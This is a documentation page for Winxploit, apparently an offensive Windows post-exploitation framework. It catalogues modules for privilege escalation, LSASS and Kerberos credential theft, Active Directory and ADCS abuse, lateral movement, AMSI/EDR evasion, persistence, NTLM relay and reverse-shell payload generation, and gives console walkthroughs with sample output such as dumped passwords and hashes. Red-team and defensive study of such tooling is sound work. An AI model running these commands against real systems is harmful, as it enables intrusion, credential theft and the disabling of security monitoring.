---
layout: default
title: Module Reference
---

# Module Reference

[Back to Home](./)

Winxploit ships with over 160 modules organized into 10 categories. Each module follows a consistent interface: select with `use`, configure with `set`, check with `check`, and execute with `run`.

---

## Module Categories

| Category | Count | Description |
|---|---|---|
| [Recon](#recon) | 9 | System enumeration and reconnaissance |
| [Escalation](#escalation) | 35 | Privilege escalation techniques |
| [Credential Harvesting](#credential-harvesting) | 22 | Credential extraction and dumping |
| [Active Directory](#active-directory) | 34+ | AD-specific attacks (ADCS, ACLs, delegation, SCCM, Azure AD) |
| [Lateral Movement](#lateral-movement) | 12 | Moving between systems |
| [Evasion](#evasion) | 9 | Security control bypass |
| [Persistence](#persistence) | 14 | Maintaining access |
| [Relay](#relay) | 3 | NTLM relay and hash capture |
| [Payload](#payload) | 1 | Payload generation and encoding |
| [Auxiliary](#auxiliary) | 5 | Supporting tools and utilities |

---

## Module Path Convention

All modules follow the naming convention:

```
<category>/<subcategory>/<name>
```

For example: `escalation/potato/sweet`, `credential/lsass/mimikatz`, `ad/adcs/esc1`

---

## Recon

Reconnaissance modules enumerate the target system to identify privilege escalation vectors, installed software, network configuration, and defensive controls.

| # | Module Path | Description | OPSEC |
|---|---|---|---|
| 1 | `recon/systeminfo/profiler` | Comprehensive system profiling (OS, hotfixes, privileges, AV, .NET, PowerShell) | STEALTH |
| 2 | `recon/privileges` | Enumerate current user token privileges (SeImpersonate, SeBackup, etc.) | STEALTH |
| 3 | `recon/network` | Network configuration, interfaces, routes, DNS, open ports, ARP table | STEALTH |
| 4 | `recon/services` | Enumerate Windows services: permissions, paths, startup type, unquoted paths | LOW |
| 5 | `recon/software` | List installed software, versions, and potential vulnerable applications | STEALTH |
| 6 | `recon/patches` | Enumerate installed hotfixes and identify missing critical patches | STEALTH |
| 7 | `recon/drivers` | List loaded kernel drivers and identify potentially vulnerable drivers | LOW |
| 8 | `recon/defense` | Detect AV/EDR products, firewall rules, AppLocker policy, WDAC, Sysmon | STEALTH |
| 9 | `recon/scheduled_tasks` | Enumerate scheduled tasks with writable paths or misconfigured permissions | LOW |

### Usage Example

```bash
winxploit > use recon/systeminfo/profiler
winxploit recon(profiler) > set SESSION 1
winxploit recon(profiler) > run

[*] Running system profiler on session 1 (10.10.10.50)...

[+] System Information:
    Hostname:       DC01
    Domain:         corp.local
    OS:             Windows Server 2019 (Build 17763)
    Architecture:   x64
    Hotfixes:       12 installed (last: KB5022286, 2024-01-15)
    AV/EDR:         Windows Defender (Running)
    .NET Versions:  4.0, 4.8
    PowerShell:     5.1.17763.4644
    Privileges:     SeBackupPrivilege, SeRestorePrivilege, SeImpersonatePrivilege
    Local Admin:    No
    UAC Level:      Default (ConsentPromptBehaviorAdmin = 5)
    AMSI:           Enabled
    CLM:            FullLanguage

[+] Escalation Vectors Identified:
    [!] SeImpersonatePrivilege -> Potato attacks
    [!] SeBackupPrivilege -> Backup-based escalation
    [!] SeRestorePrivilege -> Restore-based escalation
```

---

## Escalation

Privilege escalation modules exploit misconfigurations, vulnerable services, token privileges, and kernel vulnerabilities to elevate from a standard user to SYSTEM or Administrator.

### Potato Family

The Potato family of exploits abuse the `SeImpersonatePrivilege` or `SeAssignPrimaryTokenPrivilege` to escalate from service accounts to SYSTEM.

| # | Module Path | Description | OPSEC |
|---|---|---|---|
| 1 | `escalation/potato/sweet` | Sweet Potato -- COM/DCOM NTLM reflection + token impersonation | MEDIUM |
| 2 | `escalation/potato/god` | God Potato -- Abuse `SeImpersonatePrivilege` via RPCSS named pipe | MEDIUM |
| 3 | `escalation/potato/juicy` | Juicy Potato -- CLSID-based COM server impersonation | MEDIUM |
| 4 | `escalation/potato/rotten` | Rotten Potato -- NTLM relay from fake OXID resolver | HIGH |
| 5 | `escalation/potato/rogue` | Rogue Potato -- Remote OXID resolver + impersonation | MEDIUM |
| 6 | `escalation/potato/hot` | Hot Potato -- NBNS spoofing + WPAD + NTLM relay | HIGH |
| 7 | `escalation/potato/local` | Local Potato -- NTLM local auth relay to privileged service | MEDIUM |
| 8 | `escalation/potato/coerced` | Coerced Potato -- MS-EFSR/MS-RPRN coercion to NTLM reflection | MEDIUM |
| 9 | `escalation/potato/ef` | EF Potato -- Abuse LRPC and EfsRpcOpenFileRaw | MEDIUM |
| 10 | `escalation/potato/silver` | Silver Potato -- Abuse FaxService COM for impersonation | MEDIUM |
| 11 | `escalation/potato/s4u` | S4U Potato -- Combine S4U2Self with impersonation | MEDIUM |
| 12 | `escalation/potato/generic` | Generic Potato -- Automated selection of best potato for target | MEDIUM |

### Service Abuse

| # | Module Path | Description | OPSEC |
|---|---|---|---|
| 13 | `escalation/service/binary_replace` | Replace a service binary with a payload when write access exists | HIGH |
| 14 | `escalation/service/dacl_abuse` | Modify service DACL to change binary path or configuration | MEDIUM |
| 15 | `escalation/service/dll_hijack` | Plant a malicious DLL in a service's search path | HIGH |
| 16 | `escalation/service/failure_abuse` | Abuse service failure recovery to execute arbitrary commands | MEDIUM |
| 17 | `escalation/service/unquoted_path` | Exploit unquoted service paths with spaces | HIGH |

### Token Privileges

| # | Module Path | Description | OPSEC |
|---|---|---|---|
| 18 | `escalation/privilege/sebackup` | Abuse SeBackupPrivilege to read protected files (SAM, NTDS) | LOW |
| 19 | `escalation/privilege/sedebug` | Abuse SeDebugPrivilege to inject into SYSTEM processes | MEDIUM |
| 20 | `escalation/privilege/seloaddriver` | Abuse SeLoadDriverPrivilege to load a vulnerable kernel driver | HIGH |
| 21 | `escalation/privilege/semanagevolume` | Abuse SeManageVolumePrivilege via shadow copy manipulation | MEDIUM |
| 22 | `escalation/privilege/serestore` | Abuse SeRestorePrivilege to write to protected locations | LOW |
| 23 | `escalation/privilege/setakeownership` | Abuse SeTakeOwnershipPrivilege to take ownership of system files | MEDIUM |
| 24 | `escalation/privilege/impersonation` | Generic token impersonation from SeImpersonatePrivilege | MEDIUM |

### UAC Bypass

| # | Module Path | Description | OPSEC |
|---|---|---|---|
| 25 | `escalation/uac/fodhelper` | UAC bypass via fodhelper.exe registry hijack | MEDIUM |
| 26 | `escalation/uac/eventvwr` | UAC bypass via eventvwr.exe mscfile handler hijack | MEDIUM |
| 27 | `escalation/uac/computerdefaults` | UAC bypass via computerdefaults.exe registry hijack | MEDIUM |
| 28 | `escalation/uac/sdclt` | UAC bypass via sdclt.exe IsolatedCommand registry key | MEDIUM |
| 29 | `escalation/uac/cmstp` | UAC bypass via cmstp.exe INF file COM interface | HIGH |
| 30 | `escalation/uac/disk_cleanup` | UAC bypass via scheduled task DLL hijack of disk cleanup | HIGH |
| 31 | `escalation/uac/token_duplication` | UAC bypass via token duplication from elevated process | MEDIUM |

### Registry

| # | Module Path | Description | OPSEC |
|---|---|---|---|
| 32 | `escalation/registry/always_install_elevated` | Abuse AlwaysInstallElevated for MSI-based escalation | MEDIUM |
| 33 | `escalation/registry/autorun` | Hijack autorun entries with writable paths | HIGH |
| 34 | `escalation/registry/ifeo` | Image File Execution Options debugger injection | HIGH |
| 35 | `escalation/registry/image_path` | Modify service ImagePath via writable registry keys | MEDIUM |

### Kernel

| # | Module Path | Description | OPSEC |
|---|---|---|---|
| 36 | `escalation/kernel/exploit_suggester` | Suggest kernel exploits based on OS version and patch level | STEALTH |
| 37 | `escalation/kernel/byovd` | Bring Your Own Vulnerable Driver for kernel exploitation | LOUD |
| 38 | `escalation/kernel/runner` | Execute known kernel exploits (CVE-based) | LOUD |

### PPL Bypass

| # | Module Path | Description | OPSEC |
|---|---|---|---|
| 39 | `escalation/ppl/ppl_bypass` | Bypass Protected Process Light (PPL) for LSASS access | HIGH |
| 40 | `escalation/ppl/ppl_dump` | Dump PPL-protected LSASS process memory | HIGH |

### Token Manipulation

| # | Module Path | Description | OPSEC |
|---|---|---|---|
| 41 | `escalation/token/native_token` | Native Windows API token manipulation for privilege escalation | MEDIUM |

### Usage Example

```bash
winxploit > use escalation/potato/sweet
winxploit escalation(sweet_potato) > set SESSION 1
winxploit escalation(sweet_potato) > check

[*] Checking if target is vulnerable to Sweet Potato...
[+] Target appears VULNERABLE
    - SeImpersonatePrivilege: Enabled
    - OS: Windows Server 2019 (Build 17763)
    - DCOM port available: Yes

winxploit escalation(sweet_potato) > run

[*] Executing Sweet Potato on session 1...
[*] Creating COM server on port 6666...
[*] Triggering NTLM authentication...
[*] Impersonating SYSTEM token...
[+] Success! SYSTEM shell obtained.
[+] Session 2 opened (WinRM) -> 10.10.10.50 as NT AUTHORITY\SYSTEM
```

---

## Credential Harvesting

Credential harvesting modules extract passwords, hashes, tickets, and other authentication material from the target system.

### LSASS Dumping

| # | Module Path | Description | OPSEC |
|---|---|---|---|
| 1 | `credential/lsass/mimikatz` | Extract credentials from LSASS using Mimikatz | HIGH |
| 2 | `credential/lsass/secretsdump` | Dump secrets using Impacket's secretsdump | HIGH |
| 3 | `credential/lsass/nanodump` | Dump LSASS using NanoDump (SSP-based, stealthier) | MEDIUM |
| 4 | `credential/lsass/comsvcs` | Dump LSASS via comsvcs.dll MiniDump (LOLBin) | MEDIUM |
| 5 | `credential/lsass/pypykatz` | Parse LSASS dumps offline with pypykatz | STEALTH |

### Hive Extraction

| # | Module Path | Description | OPSEC |
|---|---|---|---|
| 6 | `credential/hive/sam_dump` | Dump SAM, SYSTEM, and SECURITY registry hives | MEDIUM |
| 7 | `credential/hive/dpapi` | Decrypt DPAPI-protected credentials (master keys, blobs) | LOW |
| 8 | `credential/hive/dpapi_ng` | Decrypt DPAPI-NG (CNG DPAPI) protected secrets and certificates | LOW |

### Kerberos

| # | Module Path | Description | OPSEC |
|---|---|---|---|
| 8 | `credential/kerberos/kerberoast` | Request and extract TGS tickets for offline cracking | LOW |
| 9 | `credential/kerberos/asreproast` | Extract AS-REP hashes for accounts without pre-auth | LOW |
| 10 | `credential/kerberos/dcsync` | Replicate domain credentials via MS-DRSR (DCSync) | HIGH |
| 11 | `credential/kerberos/ticket_extract` | Extract Kerberos tickets from memory | MEDIUM |
| 12 | `credential/kerberos/diamond_ticket` | Forge Diamond/Sapphire tickets using legitimate KDC TGT modification | LOW |

### File-Based Credentials

| # | Module Path | Description | OPSEC |
|---|---|---|---|
| 12 | `credential/file/browser_creds` | Extract saved passwords from Chrome, Firefox, Edge | LOW |
| 13 | `credential/file/gpp` | Find and decrypt Group Policy Preferences passwords | STEALTH |
| 14 | `credential/file/ps_history` | Search PowerShell command history for credentials | STEALTH |
| 15 | `credential/file/unattend` | Extract credentials from unattend.xml and sysprep files | STEALTH |
| 16 | `credential/file/web_config` | Find connection strings and credentials in web.config | STEALTH |

### Registry Credentials

| # | Module Path | Description | OPSEC |
|---|---|---|---|
| 17 | `credential/registry/autologon` | Extract Autologon credentials from the registry | STEALTH |
| 18 | `credential/registry/putty` | Extract saved PuTTY/WinSCP session credentials | STEALTH |
| 19 | `credential/registry/vnc` | Extract VNC passwords from registry | STEALTH |
| 20 | `credential/registry/wifi` | Extract saved Wi-Fi passwords via netsh | LOW |

### Usage Example

```bash
winxploit > use credential/lsass/nanodump
winxploit credential(nanodump) > set SESSION 2
winxploit credential(nanodump) > run

[*] Dumping LSASS via NanoDump on session 2...
[*] Using SSP technique for stealth...
[*] LSASS PID: 672
[*] Dump created: C:\Windows\Temp\debug.dmp (3.2 MB)
[*] Downloading dump...
[*] Parsing with pypykatz...

[+] Credentials Extracted:
    CORP\administrator     P@ssw0rd!                       [Password]
    CORP\administrator     aad3b435...:2b576acbe6bc...     [NTLM]
    CORP\svc_sql           Sqlp@ss2024                     [Password]
    CORP\krbtgt            aad3b435...:7c3e886a935a...     [NTLM]

[+] 4 credentials added to store. View with 'creds'.
[*] LSASS dump cleaned up from target.
```

---

## Active Directory

Active Directory modules target domain-specific attack vectors including ADCS abuse, ACL exploitation, delegation attacks, and domain persistence.

### ADCS (Active Directory Certificate Services)

| # | Module Path | Description | OPSEC |
|---|---|---|---|
| 1 | `ad/adcs/esc1` | ESC1 -- Enrollee supplies Subject Alternative Name | LOW |
| 2 | `ad/adcs/esc2` | ESC2 -- Any Purpose EKU or SubCA certificate abuse | LOW |
| 3 | `ad/adcs/esc3` | ESC3 -- Enrollment agent certificate request abuse | LOW |
| 4 | `ad/adcs/esc4` | ESC4 -- Vulnerable certificate template ACL | LOW |
| 5 | `ad/adcs/esc5` | ESC5 -- Vulnerable PKI object access control | LOW |
| 6 | `ad/adcs/esc6` | ESC6 -- EDITF_ATTRIBUTESUBJECTALTNAME2 flag abuse | LOW |
| 7 | `ad/adcs/esc7` | ESC7 -- Vulnerable Certificate Authority access control | LOW |
| 8 | `ad/adcs/esc8` | ESC8 -- NTLM relay to AD CS HTTP enrollment endpoints | MEDIUM |
| 9 | `ad/adcs/esc9` | ESC9 -- No security extension on certificates | LOW |
| 10 | `ad/adcs/esc10` | ESC10 -- Weak certificate mapping exploitation | LOW |
| 11 | `ad/adcs/esc11` | ESC11 -- NTLM relay to ICertPassage RPC interface | MEDIUM |
| 12 | `ad/adcs/esc12` | ESC12 -- Abuse CA key stored in DPAPI | LOW |
| 13 | `ad/adcs/esc13` | ESC13 -- Issuance Policy OID group link abuse | LOW |

### ACL and GPO Abuse

| # | Module Path | Description | OPSEC |
|---|---|---|---|
| 14 | `ad/acl/abuse` | Exploit misconfigured ACLs (GenericAll, WriteDacl, WriteOwner, etc.) | MEDIUM |
| 15 | `ad/gpo/abuse` | Abuse writable GPOs for code execution across OUs | HIGH |

### Delegation

| # | Module Path | Description | OPSEC |
|---|---|---|---|
| 16 | `ad/delegation/unconstrained` | Abuse unconstrained delegation for TGT capture | MEDIUM |
| 17 | `ad/delegation/constrained` | Abuse constrained delegation via S4U2Proxy | LOW |
| 18 | `ad/delegation/rbcd` | Resource-Based Constrained Delegation abuse | MEDIUM |

### Other AD Attacks

| # | Module Path | Description | OPSEC |
|---|---|---|---|
| 19 | `ad/gmsa` | Read gMSA (Group Managed Service Account) passwords | LOW |
| 20 | `ad/laps` | Read LAPS (Local Admin Password Solution) passwords | LOW |
| 21 | `ad/shadow_credentials` | Add shadow credentials to a target for PKINIT auth | MEDIUM |
| 22 | `ad/coercion` | Coerce NTLM authentication via MS-EFSR, MS-RPRN, PetitPotam | MEDIUM |

### SCCM (System Center Configuration Manager)

| # | Module Path | Description | OPSEC |
|---|---|---|---|
| 23 | `ad/sccm/sccm_enum` | Enumerate SCCM site servers, distribution points, and configuration | LOW |
| 24 | `ad/sccm/sccm_naa` | Extract Network Access Account (NAA) credentials from SCCM | MEDIUM |
| 25 | `ad/sccm/sccm_push` | Abuse SCCM client push installation for credential capture | HIGH |
| 26 | `ad/sccm/sccm_cmpivot` | Execute CMPivot queries on SCCM-managed clients | MEDIUM |
| 27 | `ad/sccm/sccm_deploy` | Deploy applications or scripts via SCCM for code execution | HIGH |
| 28 | `ad/sccm/sccm_takeover` | Full SCCM site takeover via admin role abuse or hierarchy takeover | LOUD |

### Azure AD Hybrid

| # | Module Path | Description | OPSEC |
|---|---|---|---|
| 29 | `ad/azure/aad_enum` | Enumerate Azure AD Connect, sync accounts, and hybrid configuration | LOW |
| 30 | `ad/azure/prt_theft` | Steal Primary Refresh Token (PRT) for Azure AD SSO abuse | MEDIUM |
| 31 | `ad/azure/aad_connect` | Extract Azure AD Connect sync credentials (MSOL account) | MEDIUM |
| 32 | `ad/azure/seamless_sso` | Abuse Azure AD Seamless SSO computer account for silver ticket | LOW |
| 33 | `ad/azure/managed_identity` | Abuse Azure Managed Identity tokens from hybrid-joined machines | LOW |
| 34 | `ad/azure/prt_cookie` | Generate PRT cookie for browser-based Azure AD access | MEDIUM |

### Usage Example

```bash
# ADCS ESC1 attack
winxploit > use ad/adcs/esc1
winxploit ad(esc1) > set SESSION 1
winxploit ad(esc1) > set CA corp-DC01-CA
winxploit ad(esc1) > set TEMPLATE VulnerableTemplate
winxploit ad(esc1) > set TARGET_USER administrator
winxploit ad(esc1) > run

[*] Requesting certificate from corp-DC01-CA...
[*] Template: VulnerableTemplate
[*] Subject Alternative Name: administrator@corp.local
[+] Certificate obtained!
[*] Using certificate for PKINIT authentication...
[+] TGT obtained for CORP\administrator
[+] NTLM hash: aad3b435b51404eeaad3b435b51404ee:2b576acbe6bcfda7294d6bd18041b8fe
[+] Credential added to store (ID: 7)
```

---

## Lateral Movement

Lateral movement modules enable moving between systems in the network using various protocols and techniques.

| # | Module Path | Description | OPSEC |
|---|---|---|---|
| 1 | `lateral/psexec` | Remote execution via SMB service creation (PsExec-style) | HIGH |
| 2 | `lateral/smbexec` | Remote execution via SMB with minimal footprint | MEDIUM |
| 3 | `lateral/wmiexec` | Remote execution via WMI process creation | MEDIUM |
| 4 | `lateral/dcomexec` | Remote execution via DCOM objects | MEDIUM |
| 5 | `lateral/atexec` | Remote execution via scheduled task (AT/schtasks) | MEDIUM |
| 6 | `lateral/pass_the_hash` | Authenticate to remote systems using NTLM hash | MEDIUM |
| 7 | `lateral/pass_the_ticket` | Authenticate using a Kerberos TGT/TGS ticket | LOW |
| 8 | `lateral/overpass_the_hash` | Convert NTLM hash to Kerberos TGT via AS-REQ | LOW |
| 9 | `lateral/winrm` | Lateral movement via WinRM PowerShell remoting | MEDIUM |
| 10 | `lateral/rdp` | Lateral movement via RDP (Restricted Admin or SharpRDP) | MEDIUM |
| 11 | `lateral/ssh` | Lateral movement via SSH (OpenSSH for Windows) | LOW |
| 12 | `lateral/wmi_event_sub` | Persistent execution via WMI event subscription | HIGH |

### Usage Example

```bash
winxploit > use lateral/psexec
winxploit lateral(psexec) > set RHOSTS 10.10.10.51
winxploit lateral(psexec) > set USERNAME administrator
winxploit lateral(psexec) > set NTLM_HASH aad3b435b51404eeaad3b435b51404ee:2b576acbe6bcfda7294d6bd18041b8fe
winxploit lateral(psexec) > set DOMAIN corp.local
winxploit lateral(psexec) > run

[*] Connecting to 10.10.10.51:445...
[*] Creating service 'wxsvc' on target...
[*] Starting service...
[+] Session 3 opened (SMB) -> 10.10.10.51 as NT AUTHORITY\SYSTEM
[*] Service cleanup complete.
```

---

## Evasion

Evasion modules bypass or disable security controls on the target system to allow other modules to operate undetected.

| # | Module Path | Description | OPSEC |
|---|---|---|---|
| 1 | `evasion/amsi_bypass` | Bypass Antimalware Scan Interface (AMSI) in PowerShell | MEDIUM |
| 2 | `evasion/etw_patch` | Patch Event Tracing for Windows (ETW) to suppress events | MEDIUM |
| 3 | `evasion/applocker_bypass` | Bypass AppLocker application whitelisting rules | MEDIUM |
| 4 | `evasion/clm_bypass` | Bypass PowerShell Constrained Language Mode | MEDIUM |
| 5 | `evasion/defender_manipulation` | Disable or exclude paths from Windows Defender | HIGH |
| 6 | `evasion/sysmon_evasion` | Evade Sysmon logging via config manipulation or driver unload | HIGH |
| 7 | `evasion/logging_evasion` | Disable Script Block Logging, Module Logging, Transcription | MEDIUM |
| 8 | `evasion/ppid_spoofing` | Spoof parent process ID to evade behavioral detection | MEDIUM |
| 9 | `evasion/etw_ti` | Bypass ETW Threat Intelligence provider to evade kernel-level telemetry | HIGH |

### Usage Example

```bash
winxploit > use evasion/amsi_bypass
winxploit evasion(amsi_bypass) > set SESSION 1
winxploit evasion(amsi_bypass) > show options

Module options (evasion/amsi_bypass):

  Name       Current     Required  Description
  ----       -------     --------  -----------
  SESSION                yes       Session to run on
  TECHNIQUE  patch       no        Technique: patch, reflection, com_hijack

winxploit evasion(amsi_bypass) > set TECHNIQUE patch
winxploit evasion(amsi_bypass) > run

[*] Bypassing AMSI on session 1...
[*] Technique: Memory patch (amsi!AmsiScanBuffer)
[+] AMSI bypass successful. PowerShell session is now unmonitored.
```

---

## Persistence

Persistence modules establish mechanisms for maintaining access to a compromised system across reboots and user logouts.

| # | Module Path | Description | OPSEC |
|---|---|---|---|
| 1 | `persistence/scheduled_task` | Create a scheduled task for recurring execution | MEDIUM |
| 2 | `persistence/registry_run` | Add a Run/RunOnce registry key for autostart | MEDIUM |
| 3 | `persistence/service` | Install a new Windows service for persistence | HIGH |
| 4 | `persistence/startup_folder` | Drop payload in user or common Startup folder | MEDIUM |
| 5 | `persistence/wmi_event` | WMI event subscription for fileless persistence | LOW |
| 6 | `persistence/com_hijack` | COM object hijacking for execution on load | LOW |
| 7 | `persistence/dll_hijack` | DLL search order hijacking for common applications | MEDIUM |
| 8 | `persistence/bitsadmin` | BITS job for persistent download and execution | LOW |
| 9 | `persistence/golden_ticket` | Forge a Golden Ticket for domain persistence | LOUD |
| 10 | `persistence/skeleton_key` | Inject skeleton key into LSASS for universal password | LOUD |
| 11 | `persistence/netsh_helper` | Register a malicious Netsh helper DLL | LOW |
| 12 | `persistence/print_monitor` | Register a malicious print monitor DLL | MEDIUM |
| 13 | `persistence/lsa_security_package` | Register a malicious LSA security/authentication package | HIGH |
| 14 | `persistence/winlogon` | Modify Winlogon Shell or Userinit for execution at logon | MEDIUM |

### Usage Example

```bash
winxploit > use persistence/wmi_event
winxploit persistence(wmi_event) > set SESSION 2
winxploit persistence(wmi_event) > set PAYLOAD_CMD "powershell -enc <base64>"
winxploit persistence(wmi_event) > set TRIGGER logon
winxploit persistence(wmi_event) > set CLEANUP_ID wmi_persist_01
winxploit persistence(wmi_event) > run

[*] Creating WMI event subscription on session 2...
[*] Event filter: __InstanceCreationEvent (Win32_LogonSession)
[*] Consumer: CommandLineEventConsumer
[+] WMI persistence installed successfully.
[*] Cleanup ID: wmi_persist_01 (use 'cleanup wmi_persist_01' to remove)
```

---

## Auxiliary

Auxiliary modules provide supporting functionality such as password cracking, hash management, and data import/export.

| # | Module Path | Description | OPSEC |
|---|---|---|---|
| 1 | `auxiliary/hashcat` | Manage hashcat cracking jobs from the Winxploit console | N/A |
| 2 | `auxiliary/john` | Manage John the Ripper cracking jobs from the Winxploit console | N/A |
| 3 | `auxiliary/hash_exporter` | Export collected hashes in various formats (hashcat, john, plaintext) | N/A |
| 4 | `auxiliary/result_importer` | Import results from external tools (BloodHound, CrackMapExec, etc.) | N/A |
| 5 | `auxiliary/wordlist_manager` | Manage and generate wordlists for cracking operations | N/A |

### Usage Example

```bash
# Crack Kerberoast hashes with hashcat
winxploit > use auxiliary/hashcat
winxploit auxiliary(hashcat) > set HASH_TYPE kerberoast
winxploit auxiliary(hashcat) > set WORDLIST /usr/share/wordlists/rockyou.txt
winxploit auxiliary(hashcat) > set RULES best64
winxploit auxiliary(hashcat) > run

[*] Exporting 3 Kerberoast hashes from credential store...
[*] Running: hashcat -m 13100 -a 0 /tmp/wx_hashes.txt rockyou.txt -r best64.rule
[*] Job started in background (job 1). Use 'jobs' to monitor.

# Check results later
winxploit > jobs
  ID  Module             Status     Progress
  1   auxiliary/hashcat   Running    45.2% (ETA: 3m)

# When complete, cracked passwords are auto-added to creds store
[+] Cracked: CORP\svc_sql:Sqlp@ss2024
[+] 1 new credential(s) added to store.
```

---

## Relay

Relay modules provide NTLM relay capabilities, hash capture, and coordinated coercion-to-relay attack flows.

| # | Module Path | Description | OPSEC |
|---|---|---|---|
| 1 | `relay/relay_server` | Multi-protocol NTLM relay server (HTTP, SMB, LDAP, MSSQL targets) | HIGH |
| 2 | `relay/coerce_and_relay` | Orchestrate coercion + relay in a single command (PetitPotam, PrinterBug, etc.) | HIGH |
| 3 | `relay/hash_capture` | Capture NTLM hashes via SMB/HTTP listener for offline cracking | MEDIUM |

### Usage Example

```bash
winxploit > use relay/coerce_and_relay
winxploit relay(coerce_and_relay) > set SESSION 1
winxploit relay(coerce_and_relay) > set LISTENER_HOST 10.10.14.5
winxploit relay(coerce_and_relay) > set COERCE_TARGET 10.10.10.10
winxploit relay(coerce_and_relay) > set COERCE_METHOD petitpotam
winxploit relay(coerce_and_relay) > set RELAY_TARGET ldap://10.10.10.10
winxploit relay(coerce_and_relay) > run

[*] Starting relay server on 10.10.14.5...
[*] Coercing 10.10.10.10 via PetitPotam (MS-EFSR)...
[*] Incoming NTLM auth from DC01$
[*] Relaying to ldap://10.10.10.10...
[+] Relay successful! RBCD delegation configured.
```

---

## Payload

Payload modules handle payload generation, encoding, and delivery for use with other modules.

| # | Module Path | Description | OPSEC |
|---|---|---|---|
| 1 | `payload/payload_factory` | Generate payloads in multiple formats (EXE, DLL, PS1, shellcode) with encoding and evasion options | MEDIUM |

### Usage Example

```bash
winxploit > use payload/payload_factory
winxploit payload(payload_factory) > set FORMAT dll
winxploit payload(payload_factory) > set PAYLOAD reverse_shell
winxploit payload(payload_factory) > set LHOST 10.10.14.5
winxploit payload(payload_factory) > set LPORT 443
winxploit payload(payload_factory) > set EVASION true
winxploit payload(payload_factory) > run

[*] Generating DLL payload...
[*] Applying evasion techniques (AMSI bypass, ETW patch)...
[+] Payload written to: loot/payload_443.dll (12.8 KB)
```

---

## Module Quick Reference

### Finding Modules

```bash
# List all modules
winxploit > show modules

# Search by keyword
winxploit > search potato
winxploit > search kerberos
winxploit > search uac bypass

# Search by category
winxploit > search -c escalation

# Search by OPSEC level
winxploit > search -o stealth
```

### Module Workflow

```bash
# 1. Select a module
winxploit > use escalation/potato/sweet

# 2. View options
winxploit escalation(sweet_potato) > show options

# 3. View detailed info
winxploit escalation(sweet_potato) > info

# 4. Set required options
winxploit escalation(sweet_potato) > set SESSION 1

# 5. Check if vulnerable (optional)
winxploit escalation(sweet_potato) > check

# 6. Execute
winxploit escalation(sweet_potato) > run

# 7. Return to root
winxploit escalation(sweet_potato) > back
```

---

[Back to Home](./) | [Previous: Transports](transports) | [Next: OPSEC Engine](opsec)
